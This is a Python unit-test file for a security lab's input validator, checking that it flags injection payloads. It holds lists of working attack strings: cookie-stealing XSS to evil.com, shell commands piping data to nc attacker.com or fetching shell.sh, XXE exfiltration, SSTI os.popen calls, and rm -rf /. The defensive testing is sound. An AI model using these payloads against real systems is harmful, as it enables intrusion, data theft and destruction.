#!/usr/bin/env python3
"""
SecureLab Milestone 3 - Input Validation Security Tests
Created for security research and educational purposes only.

This module contains comprehensive tests for input validation and sanitization
to ensure exploits properly validate inputs, detect threats, and prevent
injection attacks during security testing.
"""

import unittest
import unittest.mock as mock
from unittest.mock import Mock, MagicMock, patch
import sys
import os

# Add project root to path for imports
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', '..'))

from exploits.common.validation import (
    InputValidator, ValidationRule, ValidationLevel, InputType, ThreatPatterns,
    ValidationResult, validate_url, validate_email, validate_sql_input, validate_web_input
)
from exploits.common.utils import InputValidator as UtilsInputValidator


class TestInputValidation(unittest.TestCase):
    """Test cases for input validation security controls."""
    
    def setUp(self):
        """Set up test fixtures."""
        self.validator = InputValidator()
        
    def test_basic_validation_levels(self):
        """Test different validation levels provide appropriate security controls."""
        dangerous_input = "<script>alert('xss')</script>"
        
        # Basic level should allow some content
        basic_rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.BASIC,
            max_length=1000
        )
        basic_result = self.validator.validate(dangerous_input, basic_rule)
        
        # Strict level should be more restrictive
        strict_rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.STRICT,
            max_length=1000
        )
        strict_result = self.validator.validate(dangerous_input, strict_rule)
        
        # Paranoid level should be most restrictive
        paranoid_rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.PARANOID,
            max_length=1000
        )
        paranoid_result = self.validator.validate(dangerous_input, paranoid_rule)
        
        # Verify escalating security measures
        self.assertGreaterEqual(len(strict_result.detected_threats), len(basic_result.detected_threats))
        self.assertGreaterEqual(len(paranoid_result.detected_threats), len(strict_result.detected_threats))
        
        # Paranoid should likely reject dangerous input
        if paranoid_result.detected_threats:
            self.assertFalse(paranoid_result.is_valid)
    
    def test_sql_injection_detection(self):
        """Test SQL injection pattern detection in input validation."""
        sql_payloads = [
            "'; DROP TABLE users; --",
            "1 UNION SELECT username,password FROM users",
            "1' OR '1'='1",
            "admin'--",
            "' OR 1=1#",
            "1; INSERT INTO users VALUES ('hacker', 'pwned')",
            "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"
        ]
        
        rule = ValidationRule(
            input_type=InputType.SQL_QUERY,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.SQL_INJECTION
        )
        
        for payload in sql_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect SQL injection threats
            self.assertTrue(
                'sql_injection' in result.detected_threats or 'sqli' in result.detected_threats,
                f"Failed to detect SQL injection in: {payload}"
            )
            
            # Strict validation should reject SQL injection attempts
            self.assertFalse(result.is_valid, f"Should reject SQL injection: {payload}")
            self.assertIn('HIGH', result.risk_level)
    
    def test_xss_injection_detection(self):
        """Test XSS injection pattern detection in input validation."""
        xss_payloads = [
            "<script>alert('xss')</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert('xss')",
            "<svg onload=alert('xss')>",
            "<iframe src=javascript:alert(1)>",
            "<%2Fscript%3E%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E",
            "<script>document.location='http://evil.com/steal.php?cookie='+document.cookie</script>",
            "\"><script>alert(String.fromCharCode(88,83,83))</script>",
            "<body onload=alert('XSS')>"
        ]
        
        rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.XSS
        )
        
        for payload in xss_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect XSS threats
            self.assertTrue(
                'xss' in result.detected_threats,
                f"Failed to detect XSS in: {payload}"
            )
            
            # Strict validation should reject XSS attempts
            self.assertFalse(result.is_valid, f"Should reject XSS: {payload}")
    
    def test_command_injection_detection(self):
        """Test command injection pattern detection in input validation."""
        command_payloads = [
            "test; cat /etc/passwd",
            "file.txt && rm -rf /",
            "input | nc attacker.com 4444",
            "`whoami`",
            "$(id)",
            "test; wget http://evil.com/shell.sh -O /tmp/shell.sh",
            "file.txt; curl http://evil.com/exfiltrate?data=$(cat /etc/shadow)",
            "input & telnet attacker.com 1234",
            "test\n\ncat /etc/hosts"
        ]
        
        rule = ValidationRule(
            input_type=InputType.SHELL_COMMAND,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.COMMAND_INJECTION
        )
        
        for payload in command_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect command injection threats
            self.assertTrue(
                'command_injection' in result.detected_threats or 'cmd_injection' in result.detected_threats,
                f"Failed to detect command injection in: {payload}"
            )
            
            # Should reject command injection attempts
            self.assertFalse(result.is_valid, f"Should reject command injection: {payload}")
    
    def test_path_traversal_detection(self):
        """Test path traversal pattern detection in input validation."""
        path_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/shadow",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "file://etc/passwd",
            "/proc/self/environ",
            "C:\\windows\\system32\\config\\sam",
            "..%252f..%252f..%252fetc%252fpasswd",
            "....\\\\....\\\\....\\\\windows\\\\system32"
        ]
        
        rule = ValidationRule(
            input_type=InputType.FILE_PATH,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.PATH_TRAVERSAL
        )
        
        for payload in path_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect path traversal threats
            self.assertTrue(
                'path_traversal' in result.detected_threats or 'lfi' in result.detected_threats,
                f"Failed to detect path traversal in: {payload}"
            )
            
            # Should reject path traversal attempts
            self.assertFalse(result.is_valid, f"Should reject path traversal: {payload}")
    
    def test_ldap_injection_detection(self):
        """Test LDAP injection pattern detection in input validation."""
        ldap_payloads = [
            "admin)(&(password=*)",
            "*)(uid=*))(|(uid=*",
            "admin))(|(cn=*)",
            "*)(objectClass=*",
            "admin)((|",
            ")(&(objectClass=user)(cn=*))",
            "admin))(|(password=*))",
            "*)(mail=*@*"
        ]
        
        rule = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.LDAP_INJECTION
        )
        
        for payload in ldap_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect LDAP injection threats
            self.assertTrue(
                'ldap_injection' in result.detected_threats or 'ldap' in result.detected_threats,
                f"Failed to detect LDAP injection in: {payload}"
            )
            
            # Should reject LDAP injection attempts
            self.assertFalse(result.is_valid, f"Should reject LDAP injection: {payload}")
    
    def test_xxe_injection_detection(self):
        """Test XXE injection pattern detection in input validation."""
        xxe_payloads = [
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<!DOCTYPE replace [<!ENTITY ent SYSTEM "file:///etc/shadow"> ]><userInfo><firstName>John</firstName><lastName>&ent;</lastName></userInfo>',
            '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///c:/boot.ini" >]><foo>&xxe;</foo>',
            '<!DOCTYPE data [<!ENTITY file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><data>&file;</data>',
            '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>',
            '<!ENTITY % file SYSTEM "file:///etc/hostname"><!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM \'http://attacker.com/?x=%file;\'>">%eval;%exfiltrate;'
        ]
        
        rule = ValidationRule(
            input_type=InputType.XML,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.XXE
        )
        
        for payload in xxe_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect XXE threats
            self.assertTrue(
                'xxe' in result.detected_threats,
                f"Failed to detect XXE in: {payload}"
            )
            
            # Should reject XXE attempts
            self.assertFalse(result.is_valid, f"Should reject XXE: {payload}")
    
    def test_ssti_injection_detection(self):
        """Test Server-Side Template Injection pattern detection in input validation."""
        ssti_payloads = [
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "{{config.items()}}",
            "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
            "${T(java.lang.Runtime).getRuntime().exec('cat /etc/passwd')}",
            "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
            "{%for item in ().__class__.__base__.__subclasses__()%}{%if item.__name__==\"file\"%}{{item(\"/etc/passwd\").read()}}{%endif%}{%endfor%}",
            "{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}"
        ]
        
        rule = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.STRICT,
            forbidden_patterns=ThreatPatterns.SSTI
        )
        
        for payload in ssti_payloads:
            result = self.validator.validate(payload, rule)
            
            # Should detect SSTI threats
            self.assertTrue(
                'ssti' in result.detected_threats or 'template_injection' in result.detected_threats,
                f"Failed to detect SSTI in: {payload}"
            )
            
            # Should reject SSTI attempts
            self.assertFalse(result.is_valid, f"Should reject SSTI: {payload}")
    
    def test_input_length_validation(self):
        """Test input length validation controls."""
        long_input = "A" * 10000
        
        # Test normal length limit
        rule = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.MODERATE,
            max_length=1000
        )
        result = self.validator.validate(long_input, rule)
        
        self.assertFalse(result.is_valid)
        self.assertIn("too long", result.errors[0])
        
        # Test minimum length validation
        short_input = "AB"
        rule_min = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.MODERATE,
            min_length=10
        )
        result_min = self.validator.validate(short_input, rule_min)
        
        self.assertFalse(result_min.is_valid)
        self.assertIn("too short", result_min.errors[0])
    
    def test_character_filtering(self):
        """Test character-based filtering controls."""
        test_input = "test<>\"'&123"
        
        # Test allowed characters only
        rule = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.MODERATE,
            allowed_chars="abcdefghijklmnopqrstuvwxyz0123456789"
        )
        result = self.validator.validate(test_input, rule)
        
        self.assertFalse(result.is_valid)
        self.assertIn("Invalid characters", result.errors[0])
        
        # Test forbidden characters
        rule_forbidden = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.MODERATE,
            forbidden_chars="<>\"'&"
        )
        result_forbidden = self.validator.validate(test_input, rule_forbidden)
        
        self.assertFalse(result_forbidden.is_valid)
        self.assertIn("Forbidden characters", result_forbidden.errors[0])
    
    def test_url_validation(self):
        """Test URL validation security controls."""
        # Test valid URLs
        valid_urls = [
            "http://example.com",
            "https://secure.example.com/path?param=value",
            "http://192.168.1.1:8080/test"
        ]
        
        for url in valid_urls:
            result = validate_url(url, ValidationLevel.MODERATE)
            self.assertTrue(result.is_valid, f"Should accept valid URL: {url}")
        
        # Test dangerous URLs
        dangerous_urls = [
            "javascript:alert('xss')",
            "data:text/html,<script>alert(1)</script>",
            "file:///etc/passwd",
            "ftp://evil.com/shell",
            "gopher://attacker.com:1234"
        ]
        
        for url in dangerous_urls:
            result = validate_url(url, ValidationLevel.STRICT)
            self.assertFalse(result.is_valid, f"Should reject dangerous URL: {url}")
    
    def test_email_validation(self):
        """Test email validation security controls."""
        # Test valid emails
        valid_emails = [
            "user@example.com",
            "test.user+tag@domain.co.uk",
            "admin@192.168.1.1"
        ]
        
        for email in valid_emails:
            result = validate_email(email, ValidationLevel.MODERATE)
            self.assertTrue(result.is_valid, f"Should accept valid email: {email}")
        
        # Test invalid emails
        invalid_emails = [
            "not-an-email",
            "@domain.com",
            "user@",
            "javascript:alert(1)@domain.com",
            "<script>alert(1)</script>@domain.com"
        ]
        
        for email in invalid_emails:
            result = validate_email(email, ValidationLevel.MODERATE)
            self.assertFalse(result.is_valid, f"Should reject invalid email: {email}")
    
    def test_sql_input_validation(self):
        """Test SQL input validation wrapper function."""
        # Test clean SQL
        clean_sql = "SELECT name FROM users WHERE id = 1"
        result = validate_sql_input(clean_sql, ValidationLevel.MODERATE)
        self.assertTrue(result.is_valid)
        
        # Test malicious SQL
        malicious_sql = "'; DROP TABLE users; --"
        result = validate_sql_input(malicious_sql, ValidationLevel.STRICT)
        self.assertFalse(result.is_valid)
        self.assertTrue(len(result.detected_threats) > 0)
    
    def test_web_input_validation(self):
        """Test web input validation wrapper function."""
        # Test normal web input
        normal_input = "Hello world! How are you today?"
        result = validate_web_input(normal_input, ValidationLevel.MODERATE)
        self.assertTrue(result.is_valid)
        
        # Test malicious web input
        malicious_input = "<script>alert('xss')</script>"
        result = validate_web_input(malicious_input, ValidationLevel.MODERATE)
        self.assertFalse(result.is_valid or len(result.detected_threats) == 0)
    
    def test_input_sanitization(self):
        """Test input sanitization functionality."""
        dirty_input = "<script>alert('test')</script>   \x00\x01"
        
        rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.MODERATE,
            sanitize=True,
            strip_whitespace=True
        )
        
        result = self.validator.validate(dirty_input, rule)
        
        # Sanitized input should be different and cleaner
        self.assertNotEqual(result.original_input, result.sanitized_input)
        self.assertNotIn('\x00', result.sanitized_input)
        self.assertNotIn('\x01', result.sanitized_input)
        # Should not start or end with whitespace
        self.assertEqual(result.sanitized_input, result.sanitized_input.strip())
    
    def test_multi_input_validation(self):
        """Test batch validation of multiple inputs."""
        inputs = {
            'username': 'admin',
            'password': 'secret123',
            'email': 'admin@example.com',
            'comment': '<script>alert("xss")</script>'
        }
        
        rules = {
            'username': ValidationRule(
                input_type=InputType.CUSTOM,
                level=ValidationLevel.MODERATE,
                max_length=50,
                forbidden_chars='<>&"\'`'
            ),
            'password': ValidationRule(
                input_type=InputType.CUSTOM,
                level=ValidationLevel.BASIC,
                max_length=100
            ),
            'email': ValidationRule(
                input_type=InputType.EMAIL,
                level=ValidationLevel.MODERATE
            ),
            'comment': ValidationRule(
                input_type=InputType.HTML,
                level=ValidationLevel.STRICT,
                forbidden_patterns=ThreatPatterns.XSS
            )
        }
        
        results = self.validator.validate_multiple(inputs, rules)
        
        # Check each validation result
        self.assertTrue(results['username'].is_valid)
        self.assertTrue(results['password'].is_valid)
        self.assertTrue(results['email'].is_valid)
        self.assertFalse(results['comment'].is_valid)  # Should reject XSS
        
        # Create validation summary
        summary = self.validator.create_validation_summary(results)
        
        self.assertEqual(summary['total_inputs'], 4)
        self.assertEqual(summary['valid_inputs'], 3)
        self.assertEqual(summary['invalid_inputs'], 1)
        self.assertIn('xss', summary['detected_threat_types'])
    
    def test_context_aware_validation(self):
        """Test context-aware validation with user roles and trust levels."""
        suspicious_input = "'; SELECT * FROM users--"
        
        # Test with admin context (more permissive)
        admin_context = {
            'input_type': InputType.SQL_QUERY,
            'user_role': 'admin',
            'trust_level': 'high',
            'session_valid': True,
            'max_length': 1000
        }
        
        admin_result = self.validator.validate_with_context(suspicious_input, admin_context)
        
        # Test with guest context (more restrictive)
        guest_context = {
            'input_type': InputType.SQL_QUERY,
            'user_role': 'guest',
            'trust_level': 'low',
            'session_valid': True,
            'violation_count': 0,
            'max_length': 500
        }
        
        guest_result = self.validator.validate_with_context(suspicious_input, guest_context)
        
        # Guest validation should be more restrictive
        self.assertGreaterEqual(
            guest_result.risk_level, 
            admin_result.risk_level
        )
        
        # Check context analysis was performed
        self.assertIn('context_analysis', guest_result.__dict__)
        self.assertEqual(guest_result.context_analysis['user_role'], 'guest')
    
    def test_ml_style_batch_scoring(self):
        """Test ML-style threat scoring for batch validation."""
        inputs = {
            'clean_input': 'This is normal text',
            'sql_injection': "'; DROP TABLE users--",
            'xss_attack': '<script>alert("xss")</script>',
            'mixed_threat': "test'; alert('xss')--"
        }
        
        results = self.validator.batch_validate_with_ml_scoring(inputs)
        
        # Check overall structure
        self.assertIn('validation_results', results)
        self.assertIn('threat_scores', results)
        self.assertIn('overall_threat_score', results)
        self.assertIn('risk_category', results)
        self.assertIn('recommendations', results)
        
        # Check threat scoring
        self.assertLess(results['threat_scores']['clean_input'], 10)  # Low threat
        self.assertGreater(results['threat_scores']['sql_injection'], 50)  # High threat
        self.assertGreater(results['threat_scores']['xss_attack'], 30)  # Medium threat
        
        # Check overall risk assessment
        if results['overall_threat_score'] >= 50:
            self.assertIn(results['risk_category'], ['HIGH', 'CRITICAL'])
        
        # Should have security recommendations
        self.assertGreater(len(results['recommendations']), 0)
    
    def test_adaptive_rules(self):
        """Test adaptive validation rules based on target configuration."""
        target_configs = [
            {
                'protection_level': 'high',
                'waf_type': 'cloudflare',
                'target_type': 'web'
            },
            {
                'protection_level': 'low',
                'waf_type': 'unknown',
                'target_type': 'database'
            }
        ]
        
        for target_config in target_configs:
            rule = self.validator.create_adaptive_rule(target_config, InputType.CUSTOM)
            
            # High protection should create stricter rules
            if target_config['protection_level'] == 'high':
                self.assertIn(rule.level, [ValidationLevel.STRICT, ValidationLevel.PARANOID])
            else:
                self.assertEqual(rule.level, ValidationLevel.MODERATE)
            
            # WAF presence should add forbidden patterns
            if target_config['waf_type'] != 'unknown':
                self.assertIsNotNone(rule.forbidden_patterns)
    
    def test_utils_input_validator(self):
        """Test utility input validator functions."""
        utils_validator = UtilsInputValidator()
        
        # Test URL validation
        self.assertTrue(utils_validator.is_valid_url("https://example.com"))
        self.assertFalse(utils_validator.is_valid_url("javascript:alert(1)"))
        
        # Test IP validation
        self.assertTrue(utils_validator.is_valid_ip("192.168.1.1"))
        self.assertFalse(utils_validator.is_valid_ip("256.256.256.256"))
        
        # Test port validation
        self.assertTrue(utils_validator.is_valid_port(80))
        self.assertTrue(utils_validator.is_valid_port("443"))
        self.assertFalse(utils_validator.is_valid_port(70000))
        
        # Test payload validation
        self.assertTrue(utils_validator.validate_payload("<script>alert(1)</script>"))
        self.assertFalse(utils_validator.validate_payload("rm -rf /"))
        
        # Test string sanitization
        dirty_string = "<script>alert('xss')</script>\x00\x01"
        clean_string = utils_validator.sanitize_string(dirty_string)
        self.assertNotIn('\x00', clean_string)
        self.assertNotIn('\x01', clean_string)
    
    def test_injection_parameter_validation(self):
        """Test validation specifically for injection testing parameters."""
        # Test common injection parameters with validation
        injection_params = [
            'id', 'user', 'search', 'q', 'category', 'sort', 'filter',
            'username', 'password', 'token', 'session', 'callback'
        ]
        
        dangerous_values = [
            "'; DROP TABLE users--",
            '<script>alert("xss")</script>',
            "../../../etc/passwd",
            "{{7*7}}",
            "javascript:alert(1)"
        ]
        
        # Each parameter should properly validate dangerous values
        for param in injection_params:
            for value in dangerous_values:
                # Create appropriate rule based on parameter
                if 'password' in param or 'token' in param:
                    # More lenient for password fields (but still check threats)
                    rule = ValidationRule(
                        input_type=InputType.CUSTOM,
                        level=ValidationLevel.MODERATE
                    )
                else:
                    # Strict for other parameters
                    rule = ValidationRule(
                        input_type=InputType.CUSTOM,
                        level=ValidationLevel.STRICT
                    )
                
                result = self.validator.validate(value, rule)
                
                # Should detect threats in any parameter
                if rule.level == ValidationLevel.STRICT:
                    self.assertTrue(
                        len(result.detected_threats) > 0 or not result.is_valid,
                        f"Failed to detect threat in {param}={value}"
                    )
    
    def test_encoding_bypass_detection(self):
        """Test detection of encoding bypass attempts in validation."""
        bypass_payloads = [
            # URL encoding
            "%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
            # Double URL encoding
            "%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E",
            # HTML entities
            "&lt;script&gt;alert(1)&lt;/script&gt;",
            # Unicode encoding
            "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
            # Hex encoding
            "3c7363726970743e616c65727428312933633c2f7363726970743e",
            # Base64
            "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
            # Mixed case
            "<ScRiPt>AlErT(1)</ScRiPt>"
        ]
        
        rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.PARANOID,
            normalize_encoding=True
        )
        
        for payload in bypass_payloads:
            result = self.validator.validate(payload, rule)
            
            # Paranoid level should catch encoding bypasses
            self.assertTrue(
                len(result.detected_threats) > 0 or not result.is_valid,
                f"Failed to detect encoding bypass: {payload}"
            )
    
    def test_resource_exhaustion_prevention(self):
        """Test validation prevents resource exhaustion attacks."""
        # Test extremely long input
        massive_input = "A" * 100000
        
        rule = ValidationRule(
            input_type=InputType.CUSTOM,
            level=ValidationLevel.MODERATE,
            max_length=10000
        )
        
        result = self.validator.validate(massive_input, rule)
        
        self.assertFalse(result.is_valid)
        self.assertIn("too long", result.errors[0].lower())
        
        # Test deeply nested structures (for JSON/XML)
        nested_json = '{"a":' * 1000 + '"value"' + '}' * 1000
        
        json_rule = ValidationRule(
            input_type=InputType.JSON,
            level=ValidationLevel.MODERATE,
            max_length=5000
        )
        
        json_result = self.validator.validate(nested_json, json_rule)
        
        self.assertFalse(json_result.is_valid)
    
    def test_validation_performance(self):
        """Test validation performance doesn't degrade with complex inputs."""
        import time
        
        complex_input = """
        <script>
            var data = {
                'test': '"; DROP TABLE users--',
                'xss': '<img src=x onerror=alert(1)>',
                'path': '../../../etc/passwd',
                'cmd': 'cat /etc/passwd | nc attacker.com 4444'
            };
            {{config.items()}}
            ${{7*7}}
        </script>
        """ * 10  # Repeat to make it complex
        
        rule = ValidationRule(
            input_type=InputType.HTML,
            level=ValidationLevel.STRICT,
            max_length=50000
        )
        
        start_time = time.time()
        result = self.validator.validate(complex_input, rule)
        end_time = time.time()
        
        validation_time = end_time - start_time
        
        # Validation should complete within reasonable time (1 second)
        self.assertLess(validation_time, 1.0, 
                       "Validation took too long for complex input")
        
        # Should still detect multiple threats
        self.assertGreater(len(result.detected_threats), 0)


if __name__ == '__main__':
    # Run the tests
    unittest.main(verbosity=2)